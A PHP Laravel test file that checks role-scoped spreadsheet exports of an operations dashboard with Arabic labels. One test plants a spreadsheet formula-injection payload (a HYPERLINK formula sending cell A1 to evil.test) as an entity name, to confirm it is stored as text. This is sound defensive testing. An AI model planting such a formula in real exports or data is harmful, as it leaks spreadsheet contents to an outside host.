<?php

declare(strict_types=1);

namespace Tests\Feature\Platform;

use App\Models\User;
use App\Modules\Accounts\Models\Classification;
use App\Modules\Accounts\Models\DistributionPlace;
use App\Modules\Accounts\Models\Entity;
use App\Modules\Accounts\Models\ProviderBillingEntry;
use App\Modules\StarlinkIntake\Models\IntakeSubmission;
use App\Platform\Audit\AuditEvent;
use App\Platform\Auth\Services\PlatformPermissionService;
use App\Platform\Dashboard\DashboardExportService;
use Carbon\CarbonImmutable;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Carbon;
use Illuminate\Support\Str;
use Illuminate\Testing\TestResponse;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Spreadsheet;
use Tests\Feature\Concerns\SeedsOperationalAnalytics;
use Tests\TestCase;

/**
 * The dashboard and one card's rows, as files.
 *
 * A file is the easiest place for a boundary to leak, because nobody looks at
 * it the way they look at a page. Each test here reads the workbook back and
 * checks that it holds the sections — and only the sections — the page shows
 * the same person, and that the rows file is the drill-down's rows exactly.
 */
final class DashboardExportTest extends TestCase
{
    use RefreshDatabase;
    use SeedsOperationalAnalytics;

    private Classification $a;

    private Classification $b;

    private Entity $a1;

    private Entity $b1;

    protected function setUp(): void
    {
        parent::setUp();

        Carbon::setTestNow(CarbonImmutable::parse('2026-09-20 12:00:00'));
        $this->a = $this->classification('شركة الشام');
        $this->b = $this->classification('شركة الجنوب');
        $this->a1 = $this->entityIn($this->a, 'فرع أ١');
        $this->b1 = $this->entityIn($this->b, 'فرع ب١');

        $this->account('1300', $this->a1, 'فعال', ['financial_value_amount' => '65.00']);
        $this->account('2300', $this->b1, 'إيقاف مؤقت', ['financial_value_amount' => '130.00']);
        $this->request('device_stop', $this->a1, 'done', ['identifier_value' => '1300']);
        $this->request('device_stop', $this->a1, 'done', ['identifier_value' => '1300', 'status_updated_at' => '2026-09-07 10:00:00']);
        $this->request('fault', $this->b1, 'done', ['identifier_value' => '2300']);
    }

    /** @var list<Spreadsheet> */
    private array $loaded = [];

    protected function tearDown(): void
    {
        foreach ($this->loaded as $book) {
            $book->disconnectWorksheets();
        }
        Carbon::setTestNow();
        parent::tearDown();
    }

    // ---- the workbook holds the visible sections, and only those -----------------------

    public function test_an_administrator_s_workbook_has_a_sheet_per_visible_section(): void
    {
        $admin = $this->admin();
        $book = $this->workbook($this->download($admin, '/api/platform/dashboard/export?period=this_month'));

        $this->assertSame(['الملخص', 'العمليات', 'الطلبات', 'التفعيلات', 'الأجهزة', 'حسب التصنيف والجهة'], $book->getSheetNames());
        $summary = $this->cells($book, 'الملخص');
        $this->assertContains(['رمز الفترة', 'this_month'], $summary);
        $this->assertContains(['المنطقة الزمنية', config('app.timezone')], $summary);
        $this->assertContains(['النطاق', 'كل التصنيفات'], $summary);
        $this->assertSame(1, AuditEvent::where('action', 'dashboard.exported')->count());
    }

    public function test_a_supervisor_s_workbook_holds_their_classification_and_nothing_else(): void
    {
        $book = $this->workbook($this->download($this->supervisorOf($this->a), '/api/platform/dashboard/export'));

        $this->assertSame(['الملخص', 'العمليات', 'الطلبات', 'الأجهزة'], $book->getSheetNames());
        $flat = $this->flatten($book);
        $this->assertStringNotContainsString('شركة الجنوب', $flat);
        $this->assertStringNotContainsString('فرع ب١', $flat);
        $this->assertStringNotContainsString('2300', $flat);
        // Two stops in A, and they are the rows sheet's two data rows.
        $this->assertCount(3, $this->cells($book, 'العمليات'), 'header + two rows');
    }

    public function test_finance_gets_the_ledger_and_no_request_data(): void
    {
        $finance = $this->financeUser();
        $this->allow($finance, PlatformPermissionService::PROVIDER_BILLING_VIEW);
        $this->payment('ACC-1', '2026-09-08', '115');

        $book = $this->workbook($this->download($finance, '/api/platform/dashboard/export'));

        $this->assertSame(['الملخص', 'المالية'], $book->getSheetNames());
        $this->assertContains(['المجموع (USD)', '115.00'], $this->cells($book, 'المالية'));
        $this->assertStringNotContainsString('1300', $this->flatten($book));
    }

    public function test_billing_gets_activations_only(): void
    {
        $book = $this->workbook($this->download($this->billingUser(), '/api/platform/dashboard/export'));

        $this->assertSame(['الملخص', 'التفعيلات'], $book->getSheetNames());
    }

    public function test_nobody_s_workbook_is_a_summary_with_no_figures(): void
    {
        $employee = $this->person(User::ROLE_EMPLOYEE);
        $employee->forceFill(['account_scope_mode' => 'restricted'])->save();

        $book = $this->workbook($this->download($employee->fresh(), '/api/platform/dashboard/export'));

        $this->assertSame(['الملخص'], $book->getSheetNames());
        $this->assertStringNotContainsString('1300', $this->flatten($book));
    }

    public function test_a_hostile_name_stays_text(): void
    {
        $this->a1->forceFill(['name' => '=HYPERLINK("http://evil.test/"&A1,"x")'])->save();
        $place = DistributionPlace::query()->where('entity_id', $this->a1->id)->sole();
        IntakeSubmission::query()->update(['distribution_place_id' => $place->id]);

        $book = $this->workbook($this->download($this->admin(), '/api/platform/dashboard/operations/export?type=device_stop'));

        $found = false;
        foreach ($book->getSheetByName('العمليات')->getRowIterator() as $row) {
            foreach ($row->getCellIterator() as $cell) {
                if (str_starts_with((string) $cell->getValue(), '=HYPERLINK')) {
                    $found = true;
                    $this->assertSame(DataType::TYPE_STRING, $cell->getDataType(), 'stored as text, never a formula');
                }
            }
        }
        $this->assertTrue($found, 'the control: the hostile name really is in the file');
    }

    // ---- the rows file is the drill-down's rows ----------------------------------------

    public function test_the_rows_file_is_exactly_the_drill_down_s_rows(): void
    {
        $supervisor = $this->supervisorOf($this->a);
        $this->signInVerified($supervisor);
        $page = $this->getJson('/api/platform/dashboard/operations?type=device_stop')->assertOk();

        $book = $this->workbook($this->download($supervisor, '/api/platform/dashboard/operations/export?type=device_stop'));
        $rows = $this->cells($book, 'العمليات');

        $this->assertSame(['العمليات', 'الملخص'], $book->getSheetNames());
        $this->assertCount($page->json('total') + 1, $rows, 'header + every row');
        $this->assertSame(array_column($page->json('items'), 'reference'), array_column(array_slice($rows, 1), 0), 'same rows, same order');
        $this->assertContains(['عدد العمليات', 2], $this->cells($book, 'الملخص'));
        $this->assertContains('المنفّذ', $rows[0]);
        $this->assertSame(1, AuditEvent::where('action', 'dashboard.operations_exported')->count());
    }

    public function test_a_sender_s_rows_file_names_no_executor(): void
    {
        $sender = $this->senderOf([$this->a1]);
        $doer = $this->person(User::ROLE_EMPLOYEE);
        $doer->forceFill(['name' => 'منفذ فعلي'])->save();
        $this->request('fault', $this->a1, 'done', ['created_by_user_id' => $sender->id, 'status_updated_by_user_id' => $doer->id]);

        $book = $this->workbook($this->download($sender, '/api/platform/dashboard/operations/export?type=fault'));

        $this->assertNotContains('المنفّذ', $this->cells($book, 'العمليات')[0]);
        $this->assertStringNotContainsString('منفذ فعلي', $this->flatten($book));
    }

    public function test_the_rows_file_refuses_what_the_page_refuses(): void
    {
        $this->signInVerified($this->admin());
        $this->get('/api/platform/dashboard/operations/export?type=nope')->assertStatus(422)->assertJsonPath('code', 'validation_error');
        $this->get('/api/platform/dashboard/export?period=forever')->assertStatus(422)->assertJsonPath('code', 'validation_error');

        $this->signInVerified($this->financeUser());
        $this->get('/api/platform/dashboard/operations/export?type=device_stop')->assertStatus(403)->assertJsonPath('code', 'permission_denied');
    }

    public function test_a_file_past_the_row_limit_is_refused_before_it_is_built(): void
    {
        $this->app->when(DashboardExportService::class)->needs('$rowLimit')->give(1);
        $admin = $this->admin();
        $this->signInVerified($admin);

        $this->get('/api/platform/dashboard/operations/export?type=device_stop')
            ->assertStatus(422)->assertJsonPath('code', 'row_limit_exceeded');
        $this->get('/api/platform/dashboard/export')
            ->assertStatus(422)->assertJsonPath('code', 'row_limit_exceeded');
        $this->assertSame(0, AuditEvent::where('action', 'like', 'dashboard.%exported')->count());
        // The control: a type within the limit still downloads.
        $this->get('/api/platform/dashboard/operations/export?type=fault')->assertOk();
    }

    // ---- helpers ------------------------------------------------------------------------

    private function download(User $user, string $url): TestResponse
    {
        $this->signInVerified($user);
        $response = $this->get($url);
        $response->assertOk();
        $this->assertStringContainsString('spreadsheetml', (string) $response->headers->get('Content-Type'));

        return $response;
    }

    private function workbook(TestResponse $response): Spreadsheet
    {
        $path = tempnam(sys_get_temp_dir(), 'dashtest').'.xlsx';
        file_put_contents($path, $response->streamedContent());
        $book = IOFactory::load($path);
        @unlink($path);
        $this->loaded[] = $book;

        return $book;
    }

    /** @return list<list<mixed>> non-empty rows, trailing empties trimmed */
    private function cells(Spreadsheet $book, string $sheet): array
    {
        $rows = [];
        foreach ($book->getSheetByName($sheet)->toArray(null, false, false) as $row) {
            while ($row !== [] && ($row[array_key_last($row)] === null || $row[array_key_last($row)] === '')) {
                array_pop($row);
            }
            if ($row !== []) {
                $rows[] = $row;
            }
        }

        return $rows;
    }

    private function flatten(Spreadsheet $book): string
    {
        $out = '';
        foreach ($book->getSheetNames() as $name) {
            $out .= json_encode($this->cells($book, $name), JSON_UNESCAPED_UNICODE);
        }

        return $out;
    }

    private function payment(string $acc, string $paidOn, string $amount): void
    {
        $entry = new ProviderBillingEntry;
        $entry->public_id = (string) Str::ulid();
        $entry->submission_uuid = (string) Str::uuid();
        $entry->acc_snapshot = $acc;
        $entry->billing_account = 'bg.6';
        $entry->amount_usd = $amount;
        $entry->billing_month = substr($paidOn, 0, 7);
        $entry->due_date = $paidOn;
        $entry->paid_on = $paidOn;
        $entry->match_state = ProviderBillingEntry::MATCHED;
        $entry->recorded_by_user_id = $this->admin()->id;
        $entry->recorded_at = now();
        $entry->save();
    }
}
